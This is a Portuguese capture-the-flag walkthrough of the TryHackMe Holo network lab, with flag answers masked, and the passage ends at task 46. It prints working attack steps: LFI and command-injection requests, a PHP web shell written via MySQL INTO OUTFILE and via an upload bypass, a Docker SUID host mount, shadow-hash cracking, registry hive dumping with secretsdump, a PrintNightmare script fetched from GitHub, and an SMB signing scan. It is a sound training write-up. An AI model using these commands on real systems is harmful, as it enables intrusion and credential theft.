# Holo

[Sala na TryHackMe](https://tryhackme.com/room/hololive) · Network · Walkthrough · Hard · aplicações web, Docker, pivô e Active Directory

Este guia registra os caminhos confirmados em uma instância da Network Holo, usando a Kali local. Os valores das respostas ficam mascarados. Os endereços e resultados dependem da instância; descubra-os antes de executar comandos que alterem o laboratório.

## Preparação

Inicie a **Network Holo** e baixe o perfil VPN próprio em **Access > Networks**. Conecte-o na Kali; no WSL, o OpenVPN precisa de permissão de root para criar `tun0`. Deixe o OpenVPN executando em um terminal e confira o IP atribuído e a rota em **outro terminal**. Nesta instância, a sub-rede foi `10.200.65.0/24`.

```bash
sudo openvpn --config PERFIL_HOLO.ovpn
```

Em outro terminal:

```bash
ip -br addr show tun0
ip route get 10.200.65.33
```

Houve falhas de transferência e de SSH com o MTU inicial. Reduzir `tun0` para 1200 resolveu esse problema nesta sessão:

```bash
sudo ip link set dev tun0 mtu 1200
```

Registre descobertas e arquivos temporários fora do repositório. Para os vhosts HTTP, use um arquivo hosts temporário ou envie o cabeçalho `Host` explicitamente com `curl -H`.

O FQDN do controlador resolveu para um endereço fora da Network nesta instância. Antes de usar o ticket Kerberos no fim do percurso, faça backup do arquivo de resolução local, fixe o FQDN no IP atual do DC e confirme o resultado. Restaure o backup na limpeza final.

```bash
sudo cp /etc/hosts /tmp/holo-hosts.before
printf '%s\n' '10.200.65.30 DC-SRV01.holo.live DC-SRV01' | sudo tee -a /etc/hosts
getent hosts DC-SRV01.holo.live
```

## Tarefas 1 a 3 - acesso e caminho de ataque

### Tarefa 1, pergunta 1 - preparação

Leia o escopo da Network e identifique os hosts e flags esperados antes de iniciar a investigação.

Resposta: sem resposta textual.

### Tarefa 2, pergunta 1 - perfil de VPN

Em **Access > Networks**, selecione Holo e baixe o perfil desta Network.

Resposta: sem resposta textual.

### Tarefa 2, pergunta 2 - conexão OpenVPN

Conecte a Kali com o perfil e espere `Initialization Sequence Completed`. No WSL, use `sudo` para criar a interface `tun0`.

Resposta: sem resposta textual.

### Tarefa 2, pergunta 3 - confirmação de conexão

Atualize a página Access e confira **Connected**, IP interno e rota para a sub-rede do laboratório.

Resposta: sem resposta textual.

### Tarefa 2, pergunta 4 - método alternativo de máquina

A sala descreve a AttackBox como alternativa. A cadeia deste guia foi executada na Kali local já conectada à VPN.

Resposta: sem resposta textual.

### Tarefa 3, pergunta 1 - caminho de ataque

Leia a visão geral das etapas da Network e use a descoberta do servidor público como primeiro marco.

Resposta: sem resposta textual.

## Tarefa 4 - flags da cadeia

### Pergunta 1 - flag do contêiner

Após a execução de comandos no painel administrativo, leia `/var/www/user.txt` no contêiner. A obtenção do comando está detalhada nas Tarefas 12 e 13.

```bash
curl -sG 'http://10.200.65.33/dashboard.php' \
  -H 'Host: admin.holo.live' \
  -b 'PHPSESSID=<SESSAO_AUTENTICADA>' \
  --data-urlencode 'cmd=cat /var/www/user.txt'
```

Resposta: `HOLO{175...}`

### Pergunta 2 - flag de usuário em L-SRV01

O banco do gateway permite escrever um PHP no servidor hospedeiro. Execute `cat /var/www/user.txt` pelo arquivo criado na Tarefa 18, agora no contexto do host.

Resposta: `HOLO{379...}`

### Pergunta 3 - flag root em L-SRV01

O Docker SUID do host permite montar o sistema de arquivos do host em um contêiner temporário somente para leitura. O comando e as precauções estão na Tarefa 20; leia `/host/root/root.txt`.

Resposta: `HOLO{e16...}`

### Pergunta 4 - flag web em S-SRV01

Depois de validar o token de redefinição de `gurag`, escolha uma senha temporária para o laboratório e envie o formulário de `/password_update.php`. A resposta desse endpoint mostra a flag web. Veja a Tarefa 28.

Resposta: `HOLO{bcf...}`

### Pergunta 5 - flag root em S-SRV01

Após o upload de PHP pelo formulário da aplicação, a execução do arquivo foi confirmada como `SYSTEM`. Leia `C:\Users\Administrator\Desktop\root.txt` pelo parâmetro de comando do PHP. Veja a Tarefa 35.

Resposta: `HOLO{50f...}`

### Pergunta 6 - flag de usuário em PC-FILESRV01

Use RDP com TLS para abrir a sessão do usuário de domínio identificado. Nesta instância, SMB e RDP com NLA retornaram `STATUS_NO_LOGON_SERVERS`, mas `/sec:tls` abriu o desktop. Abra `C:\Users\watamet\Desktop\user.txt` e copie a flag.

```bash
xfreerdp /v:10.200.65.35 /u:watamet /d:HOLOLIVE \
  /p:'<SENHA_RECUPERADA>' /sec:tls /cert:ignore
```

Resposta: `HOLO{2cb...}`

### Pergunta 7 - flag root em PC-FILESRV01

No desktop acessado por RDP, confirme que o serviço `Spooler` está em execução. Nesta instância, a implementação PowerShell `Invoke-Nightmare` de Caleb Stewart/John Hammond criou um administrador local temporário. Com essa conta, leia o arquivo da área de trabalho de Administrator e remova a conta e o script ao concluir. Veja a Tarefa 43.

Resposta: `HOLO{ee7...}`

### Pergunta 8 - flag root em DC-SRV01

Após a escalação NoPac da Tarefa 48, use o ticket CIFS de Administrator emitido para o controlador. Nesta instância, `nxc smb` com o ccache executou a leitura do arquivo root; clientes SMB e WMI testados separadamente retornaram `STATUS_MORE_PROCESSING_REQUIRED`. Confirme a identidade privilegiada antes de ler `C:\Users\Administrator\Desktop\root.txt`.

Resposta: `HOLO{29d...}`

## Tarefas 5 a 7 - preparação teórica

### Tarefa 5, pergunta 1 - leitura

Leia a apresentação das técnicas usadas no laboratório.

Resposta: sem resposta textual.

### Tarefa 6, pergunta 1 - .NET

Revise os conceitos de .NET e C# indicados pela sala antes da parte Windows.

Resposta: sem resposta textual.

### Tarefa 7, pergunta 1 - Visual Studio

Revise a construção de soluções no Visual Studio conforme a tarefa de preparação.

Resposta: sem resposta textual.

## Tarefa 8 - descoberta do servidor público

Varra a sub-rede da VPN para localizar o host web e, em seguida, as portas TCP do host. `nmap` encontrou o servidor `.33` com três portas abertas: 22, 80 e 33060. A página HTTP revelou o CMS, sua versão e o título.

```bash
nmap -Pn -sT -p- --min-rate 1000 10.200.65.33
curl -sI http://10.200.65.33/
curl -s http://10.200.65.33/ | head
```

### Pergunta 1 - último octeto do servidor web

Leia o último octeto do host que respondeu na varredura HTTP.

Resposta: `3...`

### Pergunta 2 - quantidade de portas abertas

Conte as linhas `open` do scan TCP completo do servidor.

Resposta: `...`

### Pergunta 3 - CMS na porta 80

Examine HTML, cabeçalhos e recursos carregados pela página inicial para identificar o CMS.

Resposta: `Wor...`

### Pergunta 4 - versão do CMS

Leia a versão exposta no HTML ou nos arquivos do CMS servido pela porta 80.

Resposta: `5.5...`

### Pergunta 5 - título HTTP

Extraia o elemento `<title>` da resposta da página inicial.

Resposta: `hol...`

## Tarefa 9 - domínios virtuais

### Pergunta 1 - domínio usado pelas imagens da página inicial

Inspecione os atributos `src` do HTML e identifique o host que entrega as imagens.

Resposta: `www...`

### Pergunta 2 - outros dois vhosts

Teste os nomes vistos no HTML com o cabeçalho `Host`. Os dois vhosts adicionais responderam com HTTP 200 nesta instância. Informe-os em ordem alfabética.

```bash
for host in admin.holo.live dev.holo.live; do
  curl -s -o /dev/null -w "$host %{http_code}\n" \
    -H "Host: $host" http://10.200.65.33/
done
```

Resposta: `adm...`

## Tarefa 10 - arquivos expostos

### Pergunta 1 - arquivo que revela o diretório atual

Consulte `robots.txt` dos vhosts e observe a divulgação de caminhos internos.

Resposta: `rob...`

### Pergunta 2 - arquivo de imagens do domínio de desenvolvimento

No vhost `dev`, examine o código e os links de `talents.php`. A rota de imagens aponta para um PHP com parâmetro de arquivo.

Resposta: `img...`

### Pergunta 3 - caminho completo do arquivo de credenciais

Combine os caminhos mostrados pelo `robots.txt` do vhost administrativo. A requisição direta ao arquivo retorna HTTP 403, mas o caminho completo é revelado.

Resposta: `/va...`

## Tarefa 11 - ferramentas de teste

Instale as ferramentas necessárias na sua Kali e confirme que `curl`, `nmap`, Python, `nxc`, `sshuttle`, `xfreerdp` e um cliente MySQL estão disponíveis. A pergunta é uma etapa de leitura/preparação.

Resposta: sem resposta textual.

## Tarefa 12 - leitura local de arquivo no vhost de desenvolvimento

### Pergunta 1 - arquivo vulnerável

O código de `talents.php` carrega imagens pelo PHP encontrado na Tarefa 10. Teste primeiro um arquivo inofensivo, como `/etc/passwd`, pela rota indicada.

```bash
curl -sG 'http://10.200.65.33/img.php' \
  -H 'Host: dev.holo.live' \
  --data-urlencode 'file=/etc/passwd' | head
```

Resposta: `img...`

### Pergunta 2 - parâmetro vulnerável

Compare a URL de uma imagem com a requisição de teste. O nome do parâmetro aparece antes do sinal `=`.

Resposta: `f...`

### Pergunta 3 - arquivo protegido no vhost administrativo

Requisite diretamente o arquivo anunciado no `robots.txt`; o servidor responde 403. Guarde o caminho para a pergunta seguinte.

Resposta: `/va...`

### Pergunta 4 - credenciais do arquivo

Use a LFI confirmada para ler o arquivo protegido a partir do contêiner do vhost `dev`. Guarde a credencial fora do guia público.

```bash
curl -sG 'http://10.200.65.33/img.php' \
  -H 'Host: dev.holo.live' \
  --data-urlencode 'file=/var/www/admin/supersecretdir/creds.txt'
```

Resposta: `adm...`

## Tarefa 13 - execução de comandos no painel

O formulário administrativo envia usuário e senha para `action_page.php` e cria um cookie `PHPSESSID`. Guarde a sessão em um cookie jar e teste o painel com `id`.

```bash
curl -s -c holo-cookie.txt -G \
  'http://10.200.65.33/action_page.php' \
  -H 'Host: admin.holo.live' \
  --data-urlencode 'user=<USUARIO_RECUPERADO>' \
  --data-urlencode 'password=<SENHA_RECUPERADA>'

curl -s -b holo-cookie.txt -G \
  'http://10.200.65.33/dashboard.php' \
  -H 'Host: admin.holo.live' \
  --data-urlencode 'cmd=id'
```

### Pergunta 1 - arquivo vulnerável a execução remota

Observe qual PHP processa o parâmetro de comando após o login.

Resposta: `das...`

### Pergunta 2 - parâmetro vulnerável

Compare a requisição `cmd=id` com o resultado `uid=...` da resposta.

Resposta: `c...`

### Pergunta 3 - usuário do servidor web

Execute `id` no painel e leia o usuário efetivo. A execução inicial acontece no contêiner.

Resposta: `www...`

## Tarefas 14 a 17 - contêiner, gateway e banco

### Tarefa 14, pergunta 1 - acesso ao shell

O parâmetro de comando do dashboard já oferece execução. Use comandos curtos para enumerar o contêiner e guarde os resultados fora do repositório; a tarefa não pede resposta textual.

Resposta: sem resposta textual.

### Tarefa 15, pergunta 1 - ambiente do contêiner

Confira `hostname`, interfaces, rotas e arquivos de aplicação. O shell do dashboard está no contêiner, não em L-SRV01.

Resposta: sem resposta textual.

### Tarefa 15, pergunta 2 - flag no contêiner

Leia `/var/www/user.txt` pelo dashboard, como na Tarefa 4, pergunta 1. Nesta versão da sala, a flag é submetida na Tarefa 4; esta pergunta é concluída pelo botão **Check**, sem campo textual.

Resposta: sem resposta textual neste campo.

### Tarefa 16, pergunta 1 - varredura do gateway

Consulte `/proc/net/route` dentro do contêiner para encontrar o gateway e teste as portas de interesse. É uma instrução sem campo de resposta textual.

Resposta: sem resposta textual.

### Tarefa 16, pergunta 2 - gateway padrão

Converta o endereço de `/proc/net/route`, ou use `ip route` se o comando estiver instalado. Nesta instância, a rede interna Docker foi `192.168.100.0/24`.

Resposta: `192...`

### Tarefa 16, pergunta 3 - porta web alta

Teste TCP no gateway; a porta HTTP alta serve a aplicação no host.

Resposta: `8...`

### Tarefa 16, pergunta 4 - porta do banco

O outro serviço do gateway é MySQL na porta usual.

Resposta: `3...`

### Tarefa 17, pergunta 1 - endereço do banco

Leia `/var/www/admin/db_connect.php` pelo shell do contêiner e identifique o host da conexão.

Resposta: `192...`

### Tarefa 17, pergunta 2 - senha do banco

No mesmo arquivo, leia a variável de senha. Use-a somente dentro do laboratório e não a publique completa.

Resposta: `!12...`

### Tarefa 17, pergunta 3 - usuário do banco

Leia o campo de usuário passado à conexão MySQL.

Resposta: `adm...`

### Tarefa 17, pergunta 4 - nome do banco

Leia o nome da base em `db_connect.php` e confirme-o com `SHOW DATABASES`.

Resposta: `Das...`

### Tarefa 17, pergunta 5 - usuário registrado na base

Com as credenciais da aplicação, consulte as tabelas e a tabela `users`. O nome também é usado no fluxo de redefinição posterior.

```sql
SHOW TABLES;
SELECT * FROM users;
```

Resposta: `gur...`

## Tarefas 18 a 23 - sair do contêiner e criar o pivô

### Tarefa 18, pergunta 1 - exploração do banco

O usuário MySQL possui `FILE`. Nesta instância, um `SELECT` com conteúdo hexadecimal e `INTO OUTFILE` gravou um PHP em `/var/www/html` do host. Gere o hexadecimal a partir do seu próprio arquivo e execute o cliente MySQL **dentro do contêiner**, pois `192.168.100.1` é o gateway Docker. Se continuar pelo dashboard, envie a atribuição `PAYLOAD_HEX` e o comando `mysql` juntos na mesma chamada, pois cada execução HTTP é independente. Remova o PHP após o laboratório.

```bash
PAYLOAD_HEX=$(printf '%s' '<?php echo shell_exec($_GET["cmd"]); ?>' |
  xxd -p -c 9999)
mysql -h 192.168.100.1 -u admin -p'<SENHA_DO_DB_CONNECT>' \
  DashboardDB -e \
  "SELECT 0x${PAYLOAD_HEX} INTO OUTFILE '/var/www/html/holo_probe.php';"
curl -sG 'http://192.168.100.1:8080/holo_probe.php' \
  --data-urlencode 'cmd=id'
```

A requisição ao PHP confirmou `www-data` no host.

Resposta: sem resposta textual.

### Tarefa 18, pergunta 2 - usuário pedido pelo campo

Apesar da redação mencionar o banco, o campo da sala aceitou o usuário **da execução PHP no host**, mostrado por `id` na requisição acima. O processo MySQL visto em `ps` tinha outra identidade; usar esse nome no campo foi rejeitado.

Resposta: `www...`

### Tarefa 19, pergunta 1 - flag de usuário no host

Use o PHP criado pelo MySQL para executar `cat /var/www/user.txt` no host. Registre a flag na Tarefa 4.

Resposta: sem resposta textual neste campo.

### Tarefa 20, pergunta 1 - binário SUID

No host, busque arquivos com o bit SUID e identifique o Docker.

```bash
find / -perm -4000 -type f 2>/dev/null
```

Resposta: `/us...`

### Tarefa 20, pergunta 2 - primeira linha do exploit

Leia a primeira linha do exemplo de exploração SUID **mostrado no texto da sala**. Ela começa com um comando `sudo install` que prepara uma cópia local com o bit SUID; esse texto foi aceito no campo. O método de leitura da flag executado nesta instância foi o comando Docker com volume somente para leitura da pergunta seguinte.

Resposta: `sud...`

### Tarefa 20, pergunta 3 - flag root no host

O Docker SUID permitiu iniciar um contêiner temporário com `/` do host montado em `/host` somente para leitura. Leia o arquivo root e submeta-o na Tarefa 4.

```bash
docker run --rm -v /:/host:ro ubuntu:18.04 \
  cat /host/root/root.txt
```

Resposta: sem resposta textual neste campo.

### Tarefa 21, pergunta 1 - consulta ao shadow

Com o mesmo volume somente para leitura, examine `/host/etc/shadow`. Guarde o hash apenas na análise local.

Resposta: sem resposta textual.

### Tarefa 21, pergunta 2 - conta não padrão

Compare os nomes do `shadow` com as contas padrão do sistema. A conta encontrada permite SSH no host.

Resposta: `lin...`

### Tarefa 22, pergunta 1 - validação do hash

Pelo mesmo Docker com `/host` montado somente para leitura, selecione a linha de `linux-admin` em `/host/etc/shadow`. Execute o comando no host pela execução PHP obtida antes, copie apenas essa linha para `/tmp/holo-shadow-john.txt` na Kali e restrinja o acesso ao arquivo. Não coloque o hash no repositório.

```bash
docker run --rm -v /:/host:ro ubuntu:18.04 cat /host/etc/shadow \
  | awk -F: '$1 == "linux-admin" {print $1 ":" $2}'
```

Na Kali, descomprima a lista local e execute John the Ripper contra o hash SHA-512 crypt. O processo desta sessão recuperou uma senha com a lista `rockyou`.

```bash
chmod 600 /tmp/holo-shadow-john.txt
gzip -dc /usr/share/wordlists/rockyou.txt.gz > /tmp/holo-rockyou.txt
john --format=sha512crypt --wordlist=/tmp/holo-rockyou.txt --fork=4 \
  /tmp/holo-shadow-john.txt
```

Resposta: sem resposta textual.

### Tarefa 22, pergunta 2 - senha da conta

Consulte o resultado local de John; nesta sessão, `--show` confirmou um hash recuperado. A senha também foi validada por comparação com o hash e por login SSH em L-SRV01. Depois da análise, remova o hash e a cópia descomprimida da lista da Kali.

```bash
john --show --format=sha512crypt /tmp/holo-shadow-john.txt
ssh linux-admin@10.200.65.33
```

Resposta: `lin...`

### Tarefa 23, pergunta 1 - pivô

Use a conta SSH para encaminhar os destinos internos via `sshuttle`. Uma rota por host evita interferência com a VPN e funcionou para `.30`, `.31` e `.35` nesta instância.

```bash
sshuttle --method nat -r linux-admin@10.200.65.33 \
  10.200.65.30/32 10.200.65.31/32 10.200.65.35/32
```

Resposta: sem resposta textual.

## Tarefas 24 a 27 - C2 opcional na trilha

### Tarefa 24, pergunta 1 - plataforma C2

Leia a apresentação do Covenant ou da ferramenta C2 de sua escolha. A cadeia reproduzida aqui usou `sshuttle`, HTTP e RDP.

Resposta: sem resposta textual.

### Tarefa 25, pergunta 1 - listener

Revise como a ferramenta escolhida cria um listener. Este campo é uma instrução de leitura.

Resposta: sem resposta textual.

### Tarefa 26, pergunta 1 - launcher

Revise a geração de um launcher na ferramenta escolhida.

Resposta: sem resposta textual.

### Tarefa 27, pergunta 1 - tarefas do C2

Leia a conversão de ferramentas para tarefas do C2, conforme a proposta da sala.

Resposta: sem resposta textual.

## Tarefa 28 - redefinição de senha em S-SRV01

O endpoint `/password_reset.php?user=<USUARIO>` expõe `Set-Cookie: user_token=...`. O token é específico da instância. Reenvie o nome e o valor do cookie para acessar a próxima etapa do reset; após escolher uma senha temporária, `/password_update.php` exibiu a flag web. Acesse `/login.php` com a senha escolhida. O cookie jar abaixo preserva a sessão entre as requisições:

```bash
export RESET_USER='<USUARIO_DA_BASE>'
export NEW_PASS='<SENHA_FORTE_TEMPORARIA>'
curl -s -D reset-headers.txt -c holo-s-cookies.txt -G \
  'http://10.200.65.31/password_reset.php' \
  --data-urlencode "user=$RESET_USER"
TOKEN=$(awk '$6=="user_token" {print $7}' holo-s-cookies.txt)
curl -si -b holo-s-cookies.txt -c holo-s-cookies.txt -G \
  'http://10.200.65.31/password_reset.php' \
  --data-urlencode "user=$RESET_USER" \
  --data-urlencode "user_token=$TOKEN"
curl -s -b holo-s-cookies.txt -c holo-s-cookies.txt -G \
  'http://10.200.65.31/password_update.php' \
  --data-urlencode "user=$RESET_USER" \
  --data-urlencode "password=$NEW_PASS"
curl -s -b holo-s-cookies.txt -c holo-s-cookies.txt -G \
  'http://10.200.65.31/login.php' \
  --data-urlencode "user=$RESET_USER" \
  --data-urlencode "password=$NEW_PASS"
```

### Pergunta 1 - usuário redefinível

O nome vem da tabela `users` consultada na Tarefa 17 e foi aceito pelo endpoint de reset.

Resposta: `gur...`

### Pergunta 2 - nome do cookie

Leia o nome antes de `=` no cabeçalho `Set-Cookie`.

Resposta: `use...`

### Pergunta 3 - tamanho do cookie

Meça os caracteres do nome e do valor mostrados em `Set-Cookie`, sem contar `=` nem os atributos posteriores. Nesta instância, `user_token` tinha 10 caracteres e o valor 100; a sala aceitou a soma.

Resposta: `1...`

### Pergunta 4 - página do redirecionamento

Reenvie o token válido e leia o cabeçalho `Location` da resposta HTTP.

Resposta: `res...`

## Tarefas 29 a 35 - upload e execução em S-SRV01

### Tarefa 29, pergunta 1 - filtro de upload

Após o login, examine `/img_upload.php` e a requisição multipart enviada a `/upload.php`. O filtro de extensão no JavaScript do navegador foi contornado enviando a requisição diretamente com `Content-Type: image/jpeg`, mantendo a extensão PHP. Teste primeiro `whoami` no arquivo em `/images/`.

Resposta: sem resposta textual.

### Tarefa 30, pergunta 1 - AMSI

Leia como a sala instrumenta o AMSI. O upload PHP comprovado nesta instância não dependeu desse fluxo.

Resposta: sem resposta textual.

### Tarefa 31, pergunta 1 - seleção de técnica

Revise a escolha de uma técnica de ofuscação no material da sala.

Resposta: sem resposta textual.

### Tarefa 32, pergunta 1 - teste de ofuscação

Leia a etapa de teste do bypass no ambiente Windows do laboratório.

Resposta: sem resposta textual.

### Tarefa 33, pergunta 1 - avaliação do payload

Revise a tarefa de avaliação de detecção. A cadeia alternativa registrada aqui usa o upload web.

Resposta: sem resposta textual.

### Tarefa 34, pergunta 1 - integração

Leia a instrução de combinar o bypass com o payload.

Resposta: sem resposta textual.

### Tarefa 34, pergunta 2 - flags de S-SRV01

Registre as flags web e root já obtidas na Tarefa 4. O próprio campo desta pergunta não exige um novo valor textual.

Resposta: sem resposta textual neste campo.

### Tarefa 35, pergunta 1 - upload PHP

Envie um PHP de prova pelo formulário, com MIME de imagem. O arquivo ficou acessível em `/images/holo_probe.php?cmd=whoami` e executou como `SYSTEM`. Use a execução para ler a flag root de S-SRV01 e apague o arquivo ao terminar.

```bash
printf '%s\n' '<?php echo shell_exec($_GET["cmd"]); ?>' > holo_probe.php
curl -s -b holo-s-cookies.txt \
  -F 'fileToUpload=@holo_probe.php;type=image/jpeg' \
  -F 'submit=Upload Image' \
  http://10.200.65.31/upload.php
curl -sG 'http://10.200.65.31/images/holo_probe.php' \
  --data-urlencode 'cmd=whoami'
```

Resposta: sem resposta textual.

### Tarefa 35, pergunta 2 - flags de S-SRV01

Registre a flag web do reset e a flag root lida pela execução do PHP na Tarefa 4.

Resposta: sem resposta textual neste campo.

## Tarefa 36 - credenciais de domínio

### Pergunta 1 - investigação no servidor Windows

Enumere sessões, processos e a configuração de domínio de S-SRV01. Nesta instância, `nltest /dsgetdc:holo.live` falhou com erro 1355; `ipconfig /all` apontou DNS AWS, embora o DNS consultado diretamente no DC respondesse. Não confunda o hash de Administrator **local** de S-SRV01 com a credencial de domínio.

O PHP carregado na Tarefa 35 executa como `SYSTEM`. Use-o para consultar a configuração de logon automático e salvar as hives SAM, SYSTEM e SECURITY em arquivos temporários da VM. A chave `Winlogon` mostrou `DefaultUserName`, `DefaultDomainName` e `AutoAdminLogon=1`.

```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AutoAdminLogon
reg save HKLM\SAM C:\web\htdocs\images\holo_sam.hiv /y
reg save HKLM\SYSTEM C:\web\htdocs\images\holo_system.hiv /y
reg save HKLM\SECURITY C:\web\htdocs\images\holo_security.hiv /y
```

Baixe as três hives para um diretório temporário e extraia os segredos **localmente** na Kali. Não imprima hashes nem senhas completas no guia público. Apague os três arquivos da VM e da Kali ao terminar a análise.

```bash
mkdir -p ~/holo-hives && cd ~/holo-hives
for hive in sam system security; do
  curl -fsS -o "holo_${hive}.hiv" \
    "http://10.200.65.31/images/holo_${hive}.hiv"
done
impacket-secretsdump -sam holo_sam.hiv -system holo_system.hiv \
  -security holo_security.hiv LOCAL
```

Após registrar as respostas em local privado, execute `del` nos três arquivos `holo_*.hiv` **da VM** pelo shell PHP e `rm -f -- holo_sam.hiv holo_system.hiv holo_security.hiv` **na Kali**.

Resposta: sem resposta textual.

### Pergunta 2 - conta de domínio

A saída de `secretsdump` mostrou um cached logon de domínio para a conta pedida. Compare o nome com `DefaultUserName` em `Winlogon` e valide-o no DC ou por RDP TLS.

Resposta: `wat...`

### Pergunta 3 - senha da conta

Na mesma extração, o segredo LSA `DefaultPassword` revelou a senha do logon automático. A senha recuperada autenticou no DC e abriu o desktop do PC por RDP TLS. Guarde o valor fora do repositório público e remova as hives temporárias.

Resposta: `Not...`

## Tarefas 37 e 38 - acesso ao PC

### Tarefa 37, pergunta 1 - autenticação remota

Use o pivô para testar a conta contra o host identificado. Neste laboratório, SMB e NLA falharam por indisponibilidade de controlador; RDP com `/sec:tls` funcionou. Se aparecer `STATUS_NO_LOGON_SERVERS`, confira os registros DNS A e SRV no DC e compare os IPs retornados com os hosts atuais da Network. Nesta instância, alguns registros apontavam para endereços antigos, o que prejudicou a autenticação e os testes de relay.

Resposta: sem resposta textual.

### Tarefa 37, pergunta 2 - nome do endpoint

Leia o nome apresentado pelo banner SMB do host `.35` e confirme-o no desktop RDP.

Resposta: `PC-...`

### Tarefa 37, pergunta 3 - flag de usuário

Leia a flag no desktop do usuário e registre-a na Tarefa 4.

Resposta: sem resposta textual neste campo.

### Tarefa 38, pergunta 1 - AppLocker

Leia a configuração de AppLocker no PC. RDP TLS abriu o desktop sem exigir a execução de binário bloqueado.

Resposta: sem resposta textual.

### Tarefa 38, pergunta 2 - flag de usuário

Leia `C:\Users\watamet\Desktop\user.txt` e registre a flag na Tarefa 4.

Resposta: sem resposta textual neste campo.

## Tarefas 39 e 40 - defesas e versões do PC

### Tarefa 39, pergunta 1 - inventário de defesa

Use o desktop RDP para consultar produtos de segurança e políticas. O antivírus de S-SRV01 removeu uma ferramenta de memória; não use esse fato como prova automática da configuração do PC.

Resposta: sem resposta textual.

### Tarefa 39, pergunta 2 - antimalware do PC

Na parte de enumeração da sala, identifique a interface de varredura que intercepta scripts e comandos no Windows. O valor da interface foi aceito no campo da sala.

Resposta: `A...`

### Tarefa 39, pergunta 3 - antivírus do PC

No PC, consulte o estado do serviço `WinDefend` e compare-o com a identificação do antivírus solicitada pela tarefa. O nome foi aceito na sala.

Resposta: `Win...`

### Tarefa 40, pergunta 1 - versão CLR

Na sessão RDP, consulte `[Environment]::Version.ToString()` no PowerShell. O campo da sala aceitou os três primeiros componentes da versão observada.

Resposta: `4.0...`

### Tarefa 40, pergunta 2 - versão PowerShell

Use `$PSVersionTable.PSVersion` no PC. O campo da sala aceitou a representação com os três primeiros componentes observados e o último componente igual a `1`.

Resposta: `5.1...`

### Tarefa 40, pergunta 3 - build do Windows

Consulte `CurrentBuild` e `UBR` em `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion` e una os dois números com um ponto para obter a build exigida.

Resposta: `177...`

## Tarefas 41 a 44 - enumeração e privilégio local no PC

### Tarefa 41, pergunta 1 - PowerView

A tarefa orienta enumeração com PowerView. Na sessão RDP, identifique usuários e grupos relevantes; este campo é de leitura.

Resposta: sem resposta textual.

### Tarefa 42, pergunta 1 - PowerShell

Use PowerShell no desktop para inspecionar serviços, políticas e processos. Confirme `Spooler` antes da etapa de privilégio local.

Resposta: sem resposta textual.

### Tarefa 43, pergunta 1 - exploração local

O serviço `Spooler` estava em execução. Nesta instância, foi usada a [implementação Invoke-Nightmare de Caleb Stewart](https://github.com/calebstewart/CVE-2021-1675/blob/main/CVE-2021-1675.ps1) no PC para criar uma conta administradora local temporária. O arquivo de origem utilizado tinha SHA-256 `d5818e99cbdc7bf0c2cc57a8275e56506006bf7c8b78545d825e7bd9656d5281`. Confira o hash após baixar o script. Reabra o RDP com a pasta local compartilhada e copie o arquivo pelo caminho `\\tsclient\holo`:

```bash
mkdir -p "$HOME/holo-share"
curl -fL -o "$HOME/holo-share/CVE-2021-1675.ps1" \
  'https://raw.githubusercontent.com/calebstewart/CVE-2021-1675/main/CVE-2021-1675.ps1'
sha256sum "$HOME/holo-share/CVE-2021-1675.ps1"
xfreerdp /v:10.200.65.35 /u:watamet /d:HOLOLIVE \
  /p:'<SENHA_RECUPERADA>' /sec:tls /cert:ignore \
  /drive:holo,"$HOME/holo-share"
```

No PC, copie-o para `C:\Windows\Tasks`, execute-o na sessão RDP e confirme a nova conta antes de usá-la. O comando testado, com credenciais substituídas por placeholders, foi:

```powershell
Copy-Item '\\tsclient\holo\CVE-2021-1675.ps1' 'C:\Windows\Tasks\holo-nightmare.ps1'
. 'C:\Windows\Tasks\holo-nightmare.ps1'
Invoke-Nightmare -NewUser '<USUARIO_TEMPORARIO>' -NewPassword '<SENHA_FORTE_TEMPORARIA>'
```

Depois de autenticar como administrador **local**, leia a flag e remova a conta e o script do laboratório:

```bash
nxc smb 10.200.65.35 --local-auth \
  -u '<USUARIO_TEMPORARIO>' -p '<SENHA_FORTE_TEMPORARIA>' \
  -x 'type C:\Users\Administrator\Desktop\root.txt'
```

Ao concluir o laboratório, use a conta temporária para apagar o script e, por último, a própria conta. Remova também a cópia da Kali.

```bash
nxc smb 10.200.65.35 --local-auth \
  -u '<USUARIO_TEMPORARIO>' -p '<SENHA_FORTE_TEMPORARIA>' \
  -x 'del /q C:\Windows\Tasks\holo-nightmare.ps1'
nxc smb 10.200.65.35 --local-auth \
  -u '<USUARIO_TEMPORARIO>' -p '<SENHA_FORTE_TEMPORARIA>' \
  -x 'net user <USUARIO_TEMPORARIO> /delete'
rm -f -- "$HOME/holo-share/CVE-2021-1675.ps1"
```

Resposta: sem resposta textual.

### Tarefa 43, pergunta 2 - aplicação vulnerável

Liste os executáveis de `C:\Users\watamet\Applications` no PC. Identifique a aplicação de remoção de antivírus e retire a extensão `.exe` antes de preencher o campo da sala.

Resposta: `kav...`

### Tarefa 43, pergunta 3 - flag root do PC

Leia o arquivo root com a conta temporária e registre a flag na Tarefa 4.

Resposta: sem resposta textual neste campo.

### Tarefa 44, pergunta 1 - persistência

Esta etapa da sala é de leitura; a conta administradora temporária criada para confirmar a flag deve ser removida ao final do laboratório.

Resposta: sem resposta textual.

### Tarefa 44, pergunta 2 - DLL vulnerável

Leia a primeira entrada da lista de DLLs vulneráveis exibida na tarefa sobre a aplicação. Confirme a grafia e a extensão antes de preencher; esse nome foi aceito no campo da sala.

Resposta: `wow...`

## Tarefas 45 a 49 - SMB e controlador de domínio

### Tarefa 45, pergunta 1 - NTLM

Leia a etapa de preparação e identifique os hosts internos alcançáveis pelo pivô.

Resposta: sem resposta textual.

### Tarefa 46, pergunta 1 - preparação do relay

Leia a seção sobre as condições para relay NTLM e identifique os hosts internos alcançáveis pelo pivô.

Resposta: sem resposta textual.

### Tarefa 46, pergunta 2 - scan SMB signing

Varra os hosts internos para verificar a exigência de SMB signing antes de testar qualquer relay. Nesta instância, o PC, o DC e S-SRV01 aparentaram `signing: False` em respostas SMB. Isso não garante que todo tipo de relay funcionará.

```bash
nmap -Pn -p445 --script smb2-security-mode \
  10.200.65.30 10.200.65.31 10.200.65.35
```

Resposta: sem resposta textual.

### Tarefa 46, pergunta 3 - host com assinatura SMB desabilitada

